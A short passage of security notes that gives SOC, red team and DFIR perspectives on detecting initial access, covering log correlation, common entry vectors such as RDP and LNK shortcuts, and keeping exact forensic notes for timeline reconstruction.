### SOC / Blue Team Perspective

The first steps of an attack (`Initial Access`) give the best chance to cut off the chain before it escalates into privilege escalation, lateral movement, or ransomware. Always correlate authentication, process tree, command lines, and network connections.

### Red Team / Pentester Perspective

Understanding how defenders read logs for RDP, phishing binaries, `LNK` shortcuts, and USB vectors shows how critical it is to evaluate environment resilience and early detection during authorized tests.

### DFIR Perspective

Cleanly kept notes with exact paths, Event ID numbers, `Logon ID` / `Process ID` values, and chronological order make later root cause and timeline reconstruction much faster and more accurate.
